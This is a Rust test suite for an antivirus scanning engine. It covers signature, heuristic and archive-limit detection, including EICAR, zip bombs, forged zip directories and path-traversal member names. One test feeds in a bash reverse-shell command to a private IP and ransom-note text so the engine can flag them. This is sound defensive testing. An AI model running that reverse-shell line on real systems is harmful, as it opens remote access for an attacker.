use super::*;
use ss_sigdb::{BundleBody, HashSig};
use std::io::Write;

const BASELINE: &str = include_str!("../../../signatures/baseline.yar");
const HASHES: &str = include_str!("../../../signatures/hashes.json");

fn bundle(rules: &str) -> Bundle {
    let hashes: Vec<HashSig> = serde_json_lite(HASHES);
    Bundle {
        version: 1,
        published_at: 0,
        key_id: String::new(),
        sha256: String::new(),
        body: BundleBody {
            yara_rules: rules.into(),
            hashes,
            web: ss_sigdb::WebLists::default(),
            breaches: ss_sigdb::BreachData::default(),
        },
    }
}

/// Tiny parser for the fixed `hashes.json` shape (avoids a `serde_json` dev-dep here).
fn serde_json_lite(s: &str) -> Vec<HashSig> {
    s.split('{')
        .skip(1)
        .map(|obj| {
            let field = |k: &str| {
                let i = obj.find(&format!("\"{k}\"")).unwrap();
                let rest = &obj[i + k.len() + 2..];
                let start = rest.find('"').unwrap() + 1;
                let end = start + rest[start..].find('"').unwrap();
                rest[start..end].to_owned()
            };
            HashSig {
                sha256: field("sha256"),
                name: field("name"),
                level: match field("level").as_str() {
                    "pup" => ss_sigdb::SigLevel::Pup,
                    "suspicious" => ss_sigdb::SigLevel::Suspicious,
                    _ => ss_sigdb::SigLevel::Malicious,
                },
            }
        })
        .collect()
}

fn engine() -> Engine {
    Engine::from_bundle(&bundle(BASELINE), Limits::default()).expect("baseline compiles")
}

fn zip_of(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut w = zip::ZipWriter::new(Cursor::new(Vec::new()));
    let opts = zip::write::SimpleFileOptions::default()
        .compression_method(zip::CompressionMethod::Deflated);
    for (name, data) in entries {
        w.start_file(*name, opts).unwrap();
        w.write_all(data).unwrap();
    }
    w.finish().unwrap().into_inner()
}

#[test]
fn baseline_compiles_and_counts() {
    let e = engine();
    let (rules, hashes) = e.counts();
    assert!(rules >= 6, "rules = {rules}");
    assert_eq!(hashes, 1);
    assert!(Engine::validate(&bundle(BASELINE)).is_ok());
    assert!(Engine::validate(&bundle("rule broken { condition: }")).is_err());
}

#[test]
fn eicar_detected_by_hash_signature() {
    let e = engine();
    let out = e.scanner().scan_bytes("eicar.com", &eicar());
    assert_eq!(
        out.sha256_hex(),
        "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"
    );
    assert_eq!(out.verdict.level, ThreatLevel::Malicious);
    assert_eq!(out.verdict.name.as_deref(), Some("EICAR-Test-File"));
    assert!(out.verdict.is_conclusive());
}

#[test]
fn eicar_variant_detected_by_yara() {
    // EICAR allows trailing whitespace: hash differs, YARA rule must still hit.
    let mut v = eicar();
    v.extend_from_slice(b"  \r\n");
    let out = engine().scanner().scan_bytes("eicar.txt", &v);
    assert_eq!(out.verdict.level, ThreatLevel::Malicious);
    assert_eq!(out.verdict.layer, DetectionLayer::Signature);
    assert!(out.findings[0].details[0].contains("EICAR_Test_File"));
}

#[test]
fn clean_file_is_unknown() {
    let out = engine()
        .scanner()
        .scan_bytes("notes.txt", b"shopping list: milk, eggs");
    assert_eq!(out.verdict.level, ThreatLevel::Unknown);
    assert_eq!(out.findings, vec![]);
    assert!(!out.is_threat());
}

#[test]
fn pup_and_suspicious_metadata() {
    let e = engine();
    let mut s = e.scanner();
    let pup = s.scan_bytes("t.bin", b"SECURESHIELD-PUP-TEST-FILE padding");
    assert_eq!(pup.verdict.level, ThreatLevel::Pup);
    assert_eq!(pup.verdict.name.as_deref(), Some("SecureShield-PUP-Test"));
    let note = s.scan_bytes(
        "README.txt",
        b"All your files have been encrypted! Send bitcoin to decrypt. Visit http://x.onion",
    );
    assert_eq!(note.verdict.level, ThreatLevel::Suspicious);
    assert_eq!(note.verdict.confidence, 70);
    let rs = s.scan_bytes("x.sh", b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1");
    assert_eq!(rs.verdict.name.as_deref(), Some("Script.ReverseShell"));
}

#[test]
fn eicar_inside_nested_zip() {
    let inner = zip_of(&[("docs/readme.txt", b"hello"), ("eicar.com", &eicar())]);
    let outer = zip_of(&[("inner.zip", &inner)]);
    let out = engine().scanner().scan_bytes("outer.zip", &outer);
    assert_eq!(out.verdict.level, ThreatLevel::Malicious);
    let f = out
        .findings
        .iter()
        .find(|f| f.verdict.level == ThreatLevel::Malicious)
        .unwrap();
    assert_eq!(f.inner_path.as_deref(), Some("inner.zip>eicar.com"));
}

#[test]
fn archive_depth_limit() {
    let mut z = zip_of(&[("eicar.com", &eicar())]);
    for i in 0..4 {
        z = zip_of(&[(&format!("level{i}.zip"), &z)]);
    }
    let out = engine().scanner().scan_bytes("deep.zip", &z);
    assert!(out.skipped.contains(&SkipReason::ArchiveLimit));
    assert_eq!(
        out.verdict.level,
        ThreatLevel::Unknown,
        "beyond depth 3 is not unpacked"
    );
}

#[test]
fn zip_bomb_is_flagged_not_unpacked() {
    let zeros = vec![0u8; 64 * 1024 * 1024];
    let bomb = zip_of(&[("zeros.bin", &zeros)]);
    assert!(bomb.len() < 1024 * 1024);
    let out = engine().scanner().scan_bytes("bomb.zip", &bomb);
    assert_eq!(out.verdict.name.as_deref(), Some("Heur.ZipBomb"));
    assert!(out.skipped.contains(&SkipReason::ArchiveLimit));
}

#[test]
fn unpacked_total_budget() {
    let limits = Limits {
        max_unpacked_total: 10,
        ..Limits::default()
    };
    let e = Engine::from_bundle(&bundle(BASELINE), limits).unwrap();
    let z = zip_of(&[("a.txt", &[b'a'; 8]), ("eicar.com", &eicar())]);
    let out = e.scanner().scan_bytes("b.zip", &z);
    assert!(out.skipped.contains(&SkipReason::ArchiveLimit));
}

#[test]
fn large_file_is_hash_checked_only() {
    let dir = std::env::temp_dir().join(format!("ss-engine-large-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let p = dir.join("eicar.com");
    std::fs::write(&p, eicar()).unwrap();
    let limits = Limits {
        max_file_size: 10,
        ..Limits::default()
    };
    let e = Engine::from_bundle(&bundle(BASELINE), limits).unwrap();
    let out = e.scanner().scan_file(&p).unwrap();
    assert!(out.skipped.contains(&SkipReason::TooLarge));
    assert_eq!(
        out.verdict.level,
        ThreatLevel::Malicious,
        "hash signature still applies"
    );
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn garbage_zip_does_not_panic() {
    let mut z = zip_of(&[("a.txt", b"hello world"), ("b.txt", b"more")]);
    let e = engine();
    let mut s = e.scanner();
    for i in (4..z.len()).step_by(7) {
        z[i] ^= 0x5A;
        let _ = s.scan_bytes("x.zip", &z);
    }
}

#[test]
fn memory_budget_bounds_concurrent_reservations() {
    use std::sync::atomic::{AtomicU64, Ordering};
    let budget = MemoryBudget::new(100);
    let peak = AtomicU64::new(0);
    let live = AtomicU64::new(0);
    std::thread::scope(|s| {
        for _ in 0..8 {
            s.spawn(|| {
                for _ in 0..50 {
                    let _r = budget.reserve(40);
                    let now = live.fetch_add(40, Ordering::SeqCst) + 40;
                    peak.fetch_max(now, Ordering::SeqCst);
                    std::thread::yield_now();
                    live.fetch_sub(40, Ordering::SeqCst);
                }
            });
        }
    });
    assert!(
        peak.load(Ordering::SeqCst) <= 100,
        "peak {}",
        peak.load(Ordering::SeqCst)
    );
    // An oversize request is clamped and still succeeds.
    drop(budget.reserve(10_000));
}

#[test]
fn archive_time_budget() {
    let limits = Limits {
        max_object_time: Duration::ZERO,
        ..Limits::default()
    };
    let e = Engine::from_bundle(&bundle(BASELINE), limits).unwrap();
    let z = zip_of(&[("a.txt", b"a"), ("eicar.com", &eicar())]);
    std::thread::sleep(Duration::from_millis(2));
    let out = e.scanner().scan_bytes("t.zip", &z);
    assert!(out.skipped.contains(&SkipReason::Timeout));
}

#[test]
fn growing_file_is_not_read_past_the_limit() {
    // The read is capped at max_file_size + 1 regardless of the size reported
    // by metadata, so a file that grows after stat cannot force an unbounded
    // read; over-limit content falls back to the streamed hash check.
    let dir = std::env::temp_dir().join(format!("ss-engine-grow-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let p = dir.join("g.bin");
    std::fs::write(&p, eicar()).unwrap();
    let limits = Limits {
        max_file_size: 16,
        ..Limits::default()
    };
    let e = Engine::from_bundle(&bundle(BASELINE), limits).unwrap();
    let out = e.scanner().scan_file(&p).unwrap();
    assert!(out.skipped.contains(&SkipReason::TooLarge));
    assert_eq!(out.size, 68);
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn members_with_unsafe_names_are_still_scanned() {
    // Traversal / absolute names are rejected by zip's name validation; the
    // content must be scanned anyway (otherwise a bad name is an evasion trick).
    let z = zip_of(&[("../../evil.com", &eicar()), ("/abs/evil2.com", &eicar())]);
    let out = engine().scanner().scan_bytes("t.zip", &z);
    let hits = out
        .findings
        .iter()
        .filter(|f| f.verdict.level == ThreatLevel::Malicious)
        .count();
    assert_eq!(hits, 2, "{:?}", out.findings);
}

#[test]
fn oversized_zip_directory_is_rejected_before_parsing() {
    // Forge an EOCD claiming 60 000 entries (limit 10 000) on a tiny archive.
    let mut z = zip_of(&[("a.txt", b"a")]);
    let n = z.len();
    let eocd = n - 22;
    assert_eq!(&z[eocd..eocd + 4], &[0x50, 0x4b, 0x05, 0x06]);
    z[eocd + 10..eocd + 12].copy_from_slice(&60_000u16.to_le_bytes());
    assert_eq!(
        zip_directory_size(&z),
        Some((
            60_000,
            u64::from(u32::from_le_bytes(
                z[eocd + 12..eocd + 16].try_into().unwrap()
            ))
        ))
    );
    let out = engine().scanner().scan_bytes("big.zip", &z);
    assert!(out.skipped.contains(&SkipReason::ArchiveLimit));
    assert_eq!(
        out.verdict.name.as_deref(),
        Some("Heur.ZipOversizedDirectory")
    );
    // A normal archive is unaffected.
    assert_eq!(
        zip_directory_size(&zip_of(&[("a", b"1"), ("b", b"2")])).map(|x| x.0),
        Some(2)
    );
}

#[test]
fn scan_open_matches_scan_file() {
    let dir = std::env::temp_dir().join(format!("ss-engine-open-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let path = dir.join("e.com");
    std::fs::write(&path, eicar()).unwrap();
    let eng = engine();
    let mut file = std::fs::File::open(&path).unwrap();
    let via_open = eng.scanner().scan_open("e.com", &mut file).unwrap();
    let via_path = eng.scanner().scan_file(&path).unwrap();
    assert_eq!(via_open.verdict, via_path.verdict);
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn engine_is_send_and_sync() {
    fn assert_sync<T: Send + Sync>() {}
    assert_sync::<Engine>();
}
